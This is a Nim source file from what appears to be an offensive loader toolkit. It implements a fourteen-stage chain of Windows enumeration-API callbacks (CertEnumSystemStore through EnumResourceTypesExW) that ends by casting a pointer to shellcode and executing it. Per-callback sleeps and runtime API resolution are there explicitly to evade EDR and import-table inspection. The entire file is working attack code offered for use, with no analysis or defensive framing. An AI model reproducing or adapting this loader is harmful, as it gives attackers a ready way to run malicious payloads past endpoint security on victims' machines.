# injection/callback_chain.nim
# Deep Callback Chaining - 14-level sequential callbacks for EDR evasion
# Chains multiple Windows API callbacks before executing payload
# No thread creation - pure callback-driven execution
#
# IAT Hashing: When --iat-hashing is enabled, all 14 callback APIs are
# resolved at runtime via hash lookup instead of static imports.

import winim/lean
import std/[atomics, strformat]

# Calculate per-callback delay from total delay
when defined(LOADER):
  when CALLBACK_CHAIN_DELAY > 0:
    const perCallbackDelay = CALLBACK_CHAIN_DELAY div 14  # Divide total delay by 14 callbacks

# Chain context structure
type
  ChainContext = object
    gateFlags: array[32, Atomic[int32]]  # Atomic flags for single-execution gates
    nextGate: int32                       # Current callback index (0-13)
    payloadAddr: pointer                  # Final payload address to execute
    payloadSize: int                      # Payload size (for debugging)

# Windows API callback type definitions (used for casting our handlers)
type
  CertEnumSystemStoreProc = proc(
    pvSystemStore: pointer,
    dwFlags: DWORD,
    pStoreInfo: pointer,
    pvReserved: pointer,
    pvArg: pointer
  ): WINBOOL {.stdcall.}

  CertEnumSystemStoreLocationProc = proc(
    pwszStoreLocation: LPCWSTR,
    dwFlags: DWORD,
    pvReserved: pointer,
    pvArg: pointer
  ): WINBOOL {.stdcall.}

  CryptEnumOIDInfoProc = proc(
    pInfo: pointer,
    pvArg: pointer
  ): WINBOOL {.stdcall.}

  ChildEnumProc = proc(
    hwnd: HWND,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  DesktopEnumProc = proc(
    lpszDesktop: LPWSTR,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  WindowEnumProc = proc(
    hwnd: HWND,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumLoadedModulesCallback = proc(
    ModuleName: PCSTR,
    ModuleBase: DWORD64,
    ModuleSize: ULONG,
    UserContext: pointer
  ): WINBOOL {.stdcall.}

  FontEnumProc = proc(
    lpelfe: pointer,
    lpntme: pointer,
    FontType: DWORD,
    lParam: LPARAM
  ): int32 {.stdcall.}

  LangGroupLocaleEnumProc = proc(
    LanguageGroup: DWORD,
    Locale: DWORD,
    lpLocaleString: LPWSTR,
    lParam: LONG_PTR
  ): WINBOOL {.stdcall.}

  GdiEnumProc = proc(
    lpLogObject: pointer,
    lParam: LPARAM
  ): int32 {.stdcall.}

  PwrSchemesEnumProc = proc(
    uiIndex: UINT,
    dwName: DWORD,
    sName: LPWSTR,
    dwDesc: DWORD,
    sDesc: LPWSTR,
    pp: pointer,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumResTypeProc = proc(
    hModule: HMODULE,
    lpType: LPWSTR,
    lParam: LONG_PTR
  ): WINBOOL {.stdcall.}

# Function pointer types for the enum functions themselves
type
  CertEnumSystemStoreType = proc(
    dwFlags: DWORD,
    pvSystemStoreLocationPara: pointer,
    pvArg: pointer,
    pfnEnum: CertEnumSystemStoreProc
  ): WINBOOL {.stdcall.}

  CertEnumSystemStoreLocationType = proc(
    dwFlags: DWORD,
    pvArg: pointer,
    pfnEnum: CertEnumSystemStoreLocationProc
  ): WINBOOL {.stdcall.}

  CryptEnumOIDInfoType = proc(
    dwGroupId: DWORD,
    dwFlags: DWORD,
    pvArg: pointer,
    pfnEnumOIDInfo: CryptEnumOIDInfoProc
  ): WINBOOL {.stdcall.}

  EnumChildWindowsType = proc(
    hWndParent: HWND,
    lpEnumFunc: ChildEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumDesktopsWType = proc(
    hwinsta: HWINSTA,
    lpEnumFunc: DesktopEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  GetProcessWindowStationType = proc(): HWINSTA {.stdcall.}

  EnumDesktopWindowsType = proc(
    hDesktop: HDESK,
    lpfn: WindowEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumDisplayMonitorsType = proc(
    hdc: HDC,
    lprcClip: ptr RECT,
    lpfnEnum: MONITORENUMPROC,
    dwData: LPARAM
  ): WINBOOL {.stdcall.}

  EnumerateLoadedModules64Type = proc(
    hProcess: HANDLE,
    EnumLoadedModulesCallback: EnumLoadedModulesCallback,
    UserContext: pointer
  ): WINBOOL {.stdcall.}

  EnumFontFamiliesExWType = proc(
    hdc: HDC,
    lpLogfont: ptr LOGFONTW,
    lpProc: FONTENUMPROCW,
    lParam: LPARAM,
    dwFlags: DWORD
  ): int32 {.stdcall.}

  EnumFontsWType = proc(
    hdc: HDC,
    lpFaceName: LPCWSTR,
    lpFontFunc: FontEnumProc,
    lParam: LPARAM
  ): int32 {.stdcall.}

  EnumLanguageGroupLocalesWType = proc(
    lpLangGroupLocaleEnumProc: LangGroupLocaleEnumProc,
    LanguageGroup: DWORD,
    dwFlags: DWORD,
    lParam: LONG_PTR
  ): WINBOOL {.stdcall.}

  EnumObjectsType = proc(
    hdc: HDC,
    nType: int32,
    lpFunc: GdiEnumProc,
    lParam: LPARAM
  ): int32 {.stdcall.}

  EnumPwrSchemesType = proc(
    lpfn: PwrSchemesEnumProc,
    lParam: LPARAM
  ): WINBOOL {.stdcall.}

  EnumResourceTypesExWType = proc(
    hModule: HMODULE,
    lpEnumFunc: EnumResTypeProc,
    lParam: LONG_PTR,
    dwFlags: DWORD,
    LangId: LANGID
  ): WINBOOL {.stdcall.}

  GetDCType = proc(hWnd: HWND): HDC {.stdcall.}
  ReleaseDCType = proc(hWnd: HWND, hDC: HDC): int32 {.stdcall.}

# Global function pointers - resolved at runtime
var
  pCertEnumSystemStore: CertEnumSystemStoreType
  pCertEnumSystemStoreLocation: CertEnumSystemStoreLocationType
  pCryptEnumOIDInfo: CryptEnumOIDInfoType
  pEnumChildWindows: EnumChildWindowsType
  pEnumDesktopsW: EnumDesktopsWType
  pGetProcessWindowStation: GetProcessWindowStationType
  pEnumDesktopWindows: EnumDesktopWindowsType
  pEnumDisplayMonitors: EnumDisplayMonitorsType
  pEnumerateLoadedModules64: EnumerateLoadedModules64Type
  pEnumFontFamiliesExW: EnumFontFamiliesExWType
  pEnumFontsW: EnumFontsWType
  pEnumLanguageGroupLocalesW: EnumLanguageGroupLocalesWType
  pEnumObjects: EnumObjectsType
  pEnumPwrSchemes: EnumPwrSchemesType
  pEnumResourceTypesExW: EnumResourceTypesExWType
  pGetDC: GetDCType
  pReleaseDC: ReleaseDCType
  callbackApisResolved: bool = false

# Initialize callback chain APIs at runtime via GetProcAddress
# Note: These APIs use on-demand loading because their DLLs (crypt32, dbghelp, powrprof)
# aren't loaded at startup. This is fine - these are legitimate Windows enum functions
# that don't raise suspicion in IAT.
proc initCallbackChainApis() =
  if callbackApisResolved:
    return

  when defined(VERBOSE):
    echo "[*] Callback Chain: Resolving 17 APIs via GetProcAddress"

  let hCrypt32 = LoadLibraryA("crypt32.dll")
  let hUser32 = LoadLibraryA("user32.dll")
  let hGdi32 = LoadLibraryA("gdi32.dll")
  let hKernel32 = GetModuleHandleA("kernel32.dll")
  let hDbgHelp = LoadLibraryA("dbghelp.dll")
  let hPowrProf = LoadLibraryA("powrprof.dll")

  # Crypt32 APIs
  pCertEnumSystemStore = cast[CertEnumSystemStoreType](
    GetProcAddress(hCrypt32, "CertEnumSystemStore"))
  pCertEnumSystemStoreLocation = cast[CertEnumSystemStoreLocationType](
    GetProcAddress(hCrypt32, "CertEnumSystemStoreLocation"))
  pCryptEnumOIDInfo = cast[CryptEnumOIDInfoType](
    GetProcAddress(hCrypt32, "CryptEnumOIDInfo"))

  # User32 APIs
  pEnumChildWindows = cast[EnumChildWindowsType](
    GetProcAddress(hUser32, "EnumChildWindows"))
  pEnumDesktopsW = cast[EnumDesktopsWType](
    GetProcAddress(hUser32, "EnumDesktopsW"))
  pGetProcessWindowStation = cast[GetProcessWindowStationType](
    GetProcAddress(hUser32, "GetProcessWindowStation"))
  pEnumDesktopWindows = cast[EnumDesktopWindowsType](
    GetProcAddress(hUser32, "EnumDesktopWindows"))
  pEnumDisplayMonitors = cast[EnumDisplayMonitorsType](
    GetProcAddress(hUser32, "EnumDisplayMonitors"))
  pGetDC = cast[GetDCType](GetProcAddress(hUser32, "GetDC"))
  pReleaseDC = cast[ReleaseDCType](GetProcAddress(hUser32, "ReleaseDC"))

  # GDI32 APIs
  pEnumFontFamiliesExW = cast[EnumFontFamiliesExWType](
    GetProcAddress(hGdi32, "EnumFontFamiliesExW"))
  pEnumFontsW = cast[EnumFontsWType](
    GetProcAddress(hGdi32, "EnumFontsW"))
  pEnumObjects = cast[EnumObjectsType](
    GetProcAddress(hGdi32, "EnumObjects"))

  # Kernel32 APIs
  pEnumLanguageGroupLocalesW = cast[EnumLanguageGroupLocalesWType](
    GetProcAddress(hKernel32, "EnumLanguageGroupLocalesW"))
  pEnumResourceTypesExW = cast[EnumResourceTypesExWType](
    GetProcAddress(hKernel32, "EnumResourceTypesExW"))

  # DbgHelp API
  pEnumerateLoadedModules64 = cast[EnumerateLoadedModules64Type](
    GetProcAddress(hDbgHelp, "EnumerateLoadedModules64"))

  # PowrProf API
  pEnumPwrSchemes = cast[EnumPwrSchemesType](
    GetProcAddress(hPowrProf, "EnumPwrSchemes"))

  callbackApisResolved = true

  when defined(VERBOSE):
    echo "[+] Callback Chain APIs resolved"

# Execute-once gate template using load and store
template executeOnceGate(ctx: ptr ChainContext, gateIndex: int32): bool =
  let current = load(ctx.gateFlags[gateIndex], moSequentiallyConsistent)
  if current == 0:
    store(ctx.gateFlags[gateIndex], 1, moSequentiallyConsistent)
    true
  else:
    false

# Forward declaration
proc dispatchCallbackRoutines(ctx: ptr ChainContext)

#
# Individual Callback Handlers (14 callbacks)
#

# Callback 1: CertEnumSystemStore
proc certEnumSystemStoreHandler(
  pvSystemStore: pointer,
  dwFlags: DWORD,
  pStoreInfo: pointer,
  pvReserved: pointer,
  pvArg: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](pvArg)
  if not executeOnceGate(ctx, 0):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 1/14: CertEnumSystemStore"

  # Sleep between callbacks for temporal evasion
  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 2: CertEnumSystemStoreLocation
proc certEnumStoreLocationHandler(
  pwszStoreLocation: LPCWSTR,
  dwFlags: DWORD,
  pvReserved: pointer,
  pvArg: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](pvArg)
  if not executeOnceGate(ctx, 1):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 2/14: CertEnumSystemStoreLocation"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 3: CryptEnumOIDInfo
proc cryptEnumOIDInfoHandler(
  pInfo: pointer,
  pvArg: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](pvArg)
  if not executeOnceGate(ctx, 2):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 3/14: CryptEnumOIDInfo"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 4: EnumChildWindows
proc enumChildWindowsHandler(
  hwnd: HWND,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 3):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 4/14: EnumChildWindows"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 5: EnumDesktopsW
proc enumDesktopsHandler(
  lpszDesktop: LPWSTR,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 4):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 5/14: EnumDesktopsW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 6: EnumDesktopWindows
proc enumDesktopWindowsHandler(
  hwnd: HWND,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 5):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 6/14: EnumDesktopWindows"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 7: EnumDisplayMonitors
proc enumDisplayMonitorsHandler(
  hMonitor: HMONITOR,
  hdcMonitor: HDC,
  lprcMonitor: ptr RECT,
  dwData: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](dwData)
  if not executeOnceGate(ctx, 6):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 7/14: EnumDisplayMonitors"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 8: EnumerateLoadedModules64
proc enumerateLoadedModulesHandler(
  ModuleName: PCSTR,
  ModuleBase: DWORD64,
  ModuleSize: ULONG,
  UserContext: pointer
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](UserContext)
  if not executeOnceGate(ctx, 7):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 8/14: EnumerateLoadedModules64"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 9: EnumFontFamiliesExW
proc enumFontFamiliesExHandler(
  lpelfe: pointer,
  lpntme: pointer,
  FontType: DWORD,
  lParam: LPARAM
): int32 {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 8):
    return 1

  when defined(VERBOSE):
    echo "[*] Callback Chain 9/14: EnumFontFamiliesExW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return 1

# Callback 10: EnumFontsW
proc enumFontsHandler(
  lpelfe: pointer,
  lpntme: pointer,
  FontType: DWORD,
  lParam: LPARAM
): int32 {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 9):
    return 1

  when defined(VERBOSE):
    echo "[*] Callback Chain 10/14: EnumFontsW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return 1

# Callback 11: EnumLanguageGroupLocalesW
proc enumLangGroupLocalesHandler(
  LanguageGroup: DWORD,
  Locale: DWORD,
  lpLocaleString: LPWSTR,
  lParam: LONG_PTR
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 10):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 11/14: EnumLanguageGroupLocalesW"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 12: EnumObjects
proc enumObjectsHandler(
  lpLogObject: pointer,
  lParam: LPARAM
): int32 {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 11):
    return 1

  when defined(VERBOSE):
    echo "[*] Callback Chain 12/14: EnumObjects"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return 1

# Callback 13: EnumPwrSchemes
proc enumPwrSchemesHandler(
  uiIndex: UINT,
  dwName: DWORD,
  sName: LPWSTR,
  dwDesc: DWORD,
  sDesc: LPWSTR,
  pp: pointer,
  lParam: LPARAM
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 12):
    return TRUE

  when defined(VERBOSE):
    echo "[*] Callback Chain 13/14: EnumPwrSchemes"

  when defined(LOADER):
    when CALLBACK_CHAIN_DELAY > 0:
      when defined(VERBOSE):
        echo &"    [*] Sleeping {perCallbackDelay}ms"
      Sleep(cast[DWORD](perCallbackDelay))

  ctx.nextGate.inc
  dispatchCallbackRoutines(ctx)
  return TRUE

# Callback 14 (FINAL): EnumResourceTypesExW - Executes Payload
proc finalPayloadCallback(
  hModule: HMODULE,
  lpType: LPWSTR,
  lParam: LONG_PTR
): WINBOOL {.stdcall.} =
  let ctx = cast[ptr ChainContext](lParam)
  if not executeOnceGate(ctx, 13):
    return TRUE

  when defined(VERBOSE):
    echo "[+] Callback Chain 14/14: EnumResourceTypesExW - EXECUTING PAYLOAD"
    echo &"[*] Payload address: {cast[uint](ctx.payloadAddr):X}"
    echo &"[*] Payload size: {ctx.payloadSize} bytes"

  # Cast payload address to function and execute
  let shellcodeProc = cast[proc() {.stdcall.}](ctx.payloadAddr)
  shellcodeProc()

  return TRUE

#
# Dispatcher: Triggers next callback in chain
#
proc dispatchCallbackRoutines(ctx: ptr ChainContext) =
  case ctx.nextGate
  of 0:
    # Callback 1: CertEnumSystemStore
    const CERT_SYSTEM_STORE_CURRENT_USER = 0x00010000
    if pCertEnumSystemStore != nil:
      discard pCertEnumSystemStore(
        CERT_SYSTEM_STORE_CURRENT_USER,
        nil,
        cast[pointer](ctx),
        cast[CertEnumSystemStoreProc](certEnumSystemStoreHandler)
      )

  of 1:
    # Callback 2: CertEnumSystemStoreLocation
    if pCertEnumSystemStoreLocation != nil:
      discard pCertEnumSystemStoreLocation(
        0,
        cast[pointer](ctx),
        cast[CertEnumSystemStoreLocationProc](certEnumStoreLocationHandler)
      )

  of 2:
    # Callback 3: CryptEnumOIDInfo
    if pCryptEnumOIDInfo != nil:
      discard pCryptEnumOIDInfo(
        0,  # All groups
        0,  # No flags
        cast[pointer](ctx),
        cast[CryptEnumOIDInfoProc](cryptEnumOIDInfoHandler)
      )

  of 3:
    # Callback 4: EnumChildWindows
    if pEnumChildWindows != nil:
      discard pEnumChildWindows(
        cast[HWND](0),  # NULL = desktop window
        cast[ChildEnumProc](enumChildWindowsHandler),
        cast[LPARAM](ctx)
      )

  of 4:
    # Callback 5: EnumDesktopsW
    if pGetProcessWindowStation != nil and pEnumDesktopsW != nil:
      let hwinsta = pGetProcessWindowStation()
      if hwinsta != 0:
        discard pEnumDesktopsW(
          hwinsta,
          cast[DesktopEnumProc](enumDesktopsHandler),
          cast[LPARAM](ctx)
        )

  of 5:
    # Callback 6: EnumDesktopWindows
    if pEnumDesktopWindows != nil:
      discard pEnumDesktopWindows(
        cast[HDESK](0),  # NULL = current desktop
        cast[WindowEnumProc](enumDesktopWindowsHandler),
        cast[LPARAM](ctx)
      )

  of 6:
    # Callback 7: EnumDisplayMonitors
    if pEnumDisplayMonitors != nil:
      discard pEnumDisplayMonitors(
        cast[HDC](0),  # NULL
        nil,
        cast[MONITORENUMPROC](enumDisplayMonitorsHandler),
        cast[LPARAM](ctx)
      )

  of 7:
    # Callback 8: EnumerateLoadedModules64
    if pEnumerateLoadedModules64 != nil:
      discard pEnumerateLoadedModules64(
        cast[HANDLE](-1),  # Current process
        cast[EnumLoadedModulesCallback](enumerateLoadedModulesHandler),
        cast[pointer](ctx)
      )

  of 8:
    # Callback 9: EnumFontFamiliesExW
    if pGetDC != nil and pEnumFontFamiliesExW != nil and pReleaseDC != nil:
      let hdc = pGetDC(cast[HWND](0))
      if hdc != 0:
        var logfont: LOGFONTW
        logfont.lfCharSet = DEFAULT_CHARSET
        discard pEnumFontFamiliesExW(
          hdc,
          addr logfont,
          cast[FONTENUMPROCW](enumFontFamiliesExHandler),
          cast[LPARAM](ctx),
          0
        )
        discard pReleaseDC(cast[HWND](0), hdc)

  of 9:
    # Callback 10: EnumFontsW
    if pGetDC != nil and pEnumFontsW != nil and pReleaseDC != nil:
      let hdc = pGetDC(cast[HWND](0))
      if hdc != 0:
        discard pEnumFontsW(
          hdc,
          nil,  # All fonts
          cast[FontEnumProc](enumFontsHandler),
          cast[LPARAM](ctx)
        )
        discard pReleaseDC(cast[HWND](0), hdc)

  of 10:
    # Callback 11: EnumLanguageGroupLocalesW
    if pEnumLanguageGroupLocalesW != nil:
      const LGRPID_ARABIC = 0x0001
      discard pEnumLanguageGroupLocalesW(
        cast[LangGroupLocaleEnumProc](enumLangGroupLocalesHandler),
        LGRPID_ARABIC,
        0,  # No flags
        cast[LONG_PTR](ctx)
      )

  of 11:
    # Callback 12: EnumObjects
    if pGetDC != nil and pEnumObjects != nil and pReleaseDC != nil:
      let hdc = pGetDC(cast[HWND](0))
      if hdc != 0:
        const OBJ_BRUSH = 2
        discard pEnumObjects(
          hdc,
          OBJ_BRUSH,
          cast[GdiEnumProc](enumObjectsHandler),
          cast[LPARAM](ctx)
        )
        discard pReleaseDC(cast[HWND](0), hdc)

  of 12:
    # Callback 13: EnumPwrSchemes
    if pEnumPwrSchemes != nil:
      discard pEnumPwrSchemes(
        cast[PwrSchemesEnumProc](enumPwrSchemesHandler),
        cast[LPARAM](ctx)
      )

  of 13:
    # Callback 14 (FINAL): EnumResourceTypesExW
    if pEnumResourceTypesExW != nil:
      const RESOURCE_ENUM_VALIDATE = 0x0008
      discard pEnumResourceTypesExW(
        cast[HMODULE](0),  # NULL = current module
        cast[EnumResTypeProc](finalPayloadCallback),
        cast[LONG_PTR](ctx),
        RESOURCE_ENUM_VALIDATE,
        0  # Default language
      )

  else:
    when defined(VERBOSE):
      echo "[!] Callback chain completed (unexpected state)"

#
# Main Entry Point: Execute via Callback Chain
#
proc executeViaCallbackChain*(shellcodeAddr: pointer, shellcodeSize: int): bool {.exportc, dynlib.} =
  ## Main entry point for 14-level callback chain execution
  ## No thread creation - pure callback-driven execution
  ##
  ## Args:
  ##   shellcodeAddr: Pointer to shellcode (or Caro-Kann stub)
  ##   shellcodeSize: Size of shellcode/stub in bytes
  ##
  ## Returns:
  ##   true if chain started successfully

  when defined(VERBOSE):
    echo "[*] ===== CALLBACK CHAIN EXECUTION ====="
    echo "[*] Initializing 14-level deep callback chain"
    echo &"[*] Payload address: {cast[uint](shellcodeAddr):X}"
    echo &"[*] Payload size: {shellcodeSize} bytes"
    echo "[*] No CreateThread - pure callback-driven execution"
    echo ""

  # Initialize callback chain APIs (resolve function pointers)
  initCallbackChainApis()

  # Initialize chain context
  var ctx = ChainContext(
    nextGate: 0,
    payloadAddr: shellcodeAddr,
    payloadSize: shellcodeSize
  )

  # Zero out all gate flags (atomic initialization)
  for i in 0..<32:
    store(ctx.gateFlags[i], 0'i32, moSequentiallyConsistent)

  when defined(VERBOSE):
    echo "[*] Starting callback chain..."
    echo ""

  # Start the callback chain (callback 1)
  dispatchCallbackRoutines(addr ctx)

  return true
